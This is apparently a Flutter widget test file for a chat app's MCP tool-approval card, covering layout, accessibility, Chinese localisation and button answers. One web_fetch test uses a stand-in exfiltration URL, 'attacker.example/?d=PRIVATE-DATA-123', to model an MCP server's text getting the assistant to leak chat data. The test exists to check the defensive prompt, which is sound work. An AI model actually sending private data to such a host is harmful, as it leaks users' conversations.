import 'package:buddy/domain/llm/llm.dart';
import 'package:buddy/features/chat/mcp_chat_tools.dart';
import 'package:buddy/features/chat/mcp_tool_widgets.dart';
import 'package:buddy/l10n/app_localizations.dart';
import 'package:buddy/services/llm/tools/buddy_tool.dart';
import 'package:buddy/ui/theme.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:material_ui/material_ui.dart';

import 'support/l10n_host.dart';

/// The approval card (MCP_PLAN §6.2, §6.3): it brings its answers into view,
/// and says why it asks when the tool is on Ask when risky.
void main() {
  Future<PendingToolApproval> pumpCard(
    WidgetTester tester,
    ToolApprovalRequest request, {
    Locale locale = const Locale('en'),
    double above = 0,
    double listHeight = 2000,
  }) async {
    final pending = PendingToolApproval(request);
    await tester.pumpWidget(
      l10nHost(
        Align(
          alignment: Alignment.topCenter,
          child: SizedBox(
            height: listHeight,
            child: ListView(
              children: [
                SizedBox(height: above),
                McpApprovalCard(pending: pending, fontSize: 16),
              ],
            ),
          ),
        ),
        locale: locale,
        theme: AppTheme.light(),
        scaffold: true,
      ),
    );
    // The waiting spinner never settles: pump past the scroll into view.
    await tester.pump();
    await tester.pump(const Duration(milliseconds: 500));
    return pending;
  }

  ToolApprovalRequest asked(_Tool tool) =>
      ToolApprovalRequest.thirdParty(tool, const {'q': 'riverpod'});

  testWidgets('a card that lands below the window foot scrolls until its '
      'answers show', (tester) async {
    tester.view.physicalSize = const Size(844, 390);
    tester.view.devicePixelRatio = 1;
    addTearDown(tester.view.reset);
    // The card's title is just inside the list's foot, as in the reported
    // phone-on-its-side window.
    await pumpCard(tester, asked(_Tool()), above: 260, listHeight: 300);
    final list = tester.getRect(find.byType(ListView));
    for (final label in ['Allow once', 'Allow for this reply', 'Deny']) {
      final button = tester.getRect(find.text(label));
      expect(button.bottom, lessThanOrEqualTo(list.bottom), reason: label);
      expect(button.top, greaterThanOrEqualTo(list.top), reason: label);
    }
  });

  // XC-71 line 6: iOS's Reduce Motion is not in MediaQuery; the card read
  // only Android's Remove animations, so on an iPhone it scrolled smoothly.
  testWidgets('with iOS\'s Reduce Motion, it is in view at once', (
    tester,
  ) async {
    tester.view.physicalSize = const Size(844, 390);
    tester.view.devicePixelRatio = 1;
    addTearDown(tester.view.reset);
    tester.platformDispatcher.accessibilityFeaturesTestValue =
        const FakeAccessibilityFeatures(reduceMotion: true);
    addTearDown(tester.platformDispatcher.clearAccessibilityFeaturesTestValue);
    await tester.pumpWidget(
      l10nHost(
        Align(
          alignment: Alignment.topCenter,
          child: SizedBox(
            height: 300,
            child: ListView(
              children: [
                const SizedBox(height: 260),
                McpApprovalCard(
                  pending: PendingToolApproval(asked(_Tool())),
                  fontSize: 16,
                ),
              ],
            ),
          ),
        ),
        theme: AppTheme.light(),
        scaffold: true,
      ),
    );
    // The frame after the card's first: the scroll asked for has been made.
    await tester.pump();
    await tester.pump();
    final list = tester.getRect(find.byType(ListView));
    expect(
      tester.getRect(find.text('Deny')).bottom,
      lessThanOrEqualTo(list.bottom),
    );
  });

  testWidgets('Always ask offers all three answers and no note', (
    tester,
  ) async {
    await pumpCard(tester, asked(_Tool()));
    expect(find.text('Allow Context7 to run Query Documentation?'), findsOne);
    expect(find.text('Allow once'), findsOne);
    expect(find.text('Allow for this reply'), findsOne);
    expect(find.text('Deny'), findsOne);
    expect(find.textContaining('outside content'), findsNothing);
  });

  // The owner (2026-11-15): the card of an Ask when risky tool keeps its
  // outside-content note and now offers Allow for this reply too.
  testWidgets('a tool on Ask when risky, asked because of outside content, '
      'says why and offers Allow once, Allow for this reply and Deny', (
    tester,
  ) async {
    await pumpCard(
      tester,
      asked(_Tool(approval: ToolApprovalPolicy.askWhenRisky)),
    );
    expect(
      find.text(
        'This chat has read outside content, so Buddy asks before running '
        'this tool.',
      ),
      findsOne,
    );
    expect(find.text('Allow once'), findsOne);
    expect(find.text('Allow for this reply'), findsOne);
    expect(find.text('Deny'), findsOne);
  });

  testWidgets('the same in Chinese', (tester) async {
    await pumpCard(
      tester,
      asked(_Tool(approval: ToolApprovalPolicy.askWhenRisky)),
      locale: const Locale('zh'),
    );
    // Word joiners keep each word on one line.
    expect(
      find.text(
        '此对\u2060话已读\u2060取外\u2060部内\u2060容，因\u2060此 Buddy 会先询\u2060问再运'
        '\u2060行此工\u2060具。',
      ),
      findsOne,
    );
    expect(_textWithoutJoiners('外部内容'), findsOne);
    expect(find.text('允许一次'), findsOne);
    expect(find.text('本次回复中允许'), findsOne);
    expect(find.text('拒绝'), findsOne);
  });

  testWidgets('Always ask in Chinese: no note', (tester) async {
    await pumpCard(tester, asked(_Tool()), locale: const Locale('zh'));
    expect(find.text('本次回复中允许'), findsOne);
    expect(_textWithoutJoiners('外部内容'), findsNothing);
  });

  testWidgets('web_fetch reads "Allow Buddy to open <host>?" with the full '
      'URL, and no Allow for this reply', (tester) async {
    const url = 'https://attacker.example/?d=PRIVATE-DATA-123';
    await pumpCard(
      tester,
      const ToolApprovalRequest(
        toolName: 'web_fetch',
        toolTitle: 'web_fetch',
        input: {'url': url},
      ),
    );
    expect(find.text('Allow Buddy to open attacker.example?'), findsOne);
    expect(find.text(url), findsOne);
    expect(
      find.text(
        'This chat uses an MCP server, whose text can ask for a page. '
        'Opening a page can send parts of the chat to that site.',
      ),
      findsOne,
    );
    expect(find.text('Allow for this reply'), findsNothing);
    expect(find.text('Allow once'), findsOne);
    expect(find.text('Deny'), findsOne);
  });

  testWidgets('web_fetch in Chinese', (tester) async {
    await pumpCard(
      tester,
      const ToolApprovalRequest(
        toolName: 'web_fetch',
        toolTitle: 'web_fetch',
        input: {'url': 'https://example.org/a'},
      ),
      locale: const Locale('zh'),
    );
    expect(find.text('允许 Buddy 打开 example.org？'), findsOne);
  });

  // IMP-20: each button sends its own answer.
  for (final (label, answer) in [
    ('Allow once', ToolApprovalAnswer.allowOnce),
    ('Allow for this reply', ToolApprovalAnswer.allowForReply),
    ('Deny', ToolApprovalAnswer.deny),
  ]) {
    testWidgets('IMP-20: $label answers ${answer.name}', (tester) async {
      final pending = await pumpCard(tester, asked(_Tool()));
      expect(pending.answered, isFalse);
      await tester.tap(find.text(label));
      await tester.pump();
      expect(pending.answered, isTrue);
      expect(await pending.future, answer);
    });
  }

  testWidgets('IMP-20: web_fetch\'s Allow once and Deny send their answers', (
    tester,
  ) async {
    const request = ToolApprovalRequest(
      toolName: 'web_fetch',
      toolTitle: 'web_fetch',
      input: {'url': 'https://example.org/a'},
    );
    for (final (label, answer) in [
      ('Allow once', ToolApprovalAnswer.allowOnce),
      ('Deny', ToolApprovalAnswer.deny),
    ]) {
      final pending = await pumpCard(tester, request);
      await tester.tap(find.text(label));
      await tester.pump();
      expect(await pending.future, answer, reason: label);
    }
  });

  testWidgets('IMP-20: a tool on Ask when risky: each answer sends its own', (
    tester,
  ) async {
    for (final (label, answer) in [
      ('Allow once', ToolApprovalAnswer.allowOnce),
      ('Allow for this reply', ToolApprovalAnswer.allowForReply),
      ('Deny', ToolApprovalAnswer.deny),
    ]) {
      final pending = await pumpCard(
        tester,
        asked(_Tool(approval: ToolApprovalPolicy.askWhenRisky)),
      );
      await tester.tap(find.text(label));
      await tester.pump();
      expect(await pending.future, answer, reason: label);
    }
  });

  for (final locale in const [Locale('en'), Locale('zh')]) {
    testWidgets('IMP-20: a destructive tool shows "May change or delete '
        'data" ($locale); a read-write one doesn\'t', (tester) async {
      final may = lookupAppLocalizations(locale).mcpApprovalMayChange;
      await pumpCard(tester, asked(_Tool(destructive: true)), locale: locale);
      expect(find.text(may), findsOne);
      await pumpCard(tester, asked(_Tool()), locale: locale);
      expect(find.text(may), findsNothing);
    });
  }
}

/// A text holding [words] once its word joiners (U+2060) are taken out: the
/// Chinese notes join each word's characters with them, to keep each word on
/// one line, so 外部内容 never stands together in the drawn note and
/// `find.textContaining` would find nothing even with the note shown
/// (PLAT-35 line 5).
Finder _textWithoutJoiners(String words) => find.byWidgetPredicate(
  (widget) =>
      widget is Text &&
      (widget.data ?? '').replaceAll('\u2060', '').contains(words),
  description: 'text containing "$words" without its word joiners',
);

class _Tool implements ThirdPartyTool {
  _Tool({
    this.approval = ToolApprovalPolicy.alwaysAsk,
    this.destructive = false,
  });

  final bool destructive;

  @override
  final ToolApprovalPolicy approval;
  @override
  String get name => 'Context7__query-docs';
  @override
  String get serverId => 'ctx';
  @override
  String get serverTitle => 'Context7';
  @override
  String get mcpName => 'query-docs';
  @override
  String get toolTitle => 'Query Documentation';
  @override
  bool get readOnly => false;
  @override
  bool get fromGallery => true;
  @override
  bool get destructiveHint => destructive;
  @override
  ToolNetwork get network => ToolNetwork.thirdParty;
  @override
  ToolSpec spec(ToolContext ctx) =>
      ToolSpec(name: name, description: '', parameters: const {});
  @override
  Future<ToolResult> run(Map<String, dynamic> input, ToolContext ctx) async =>
      const ToolResult('');
}
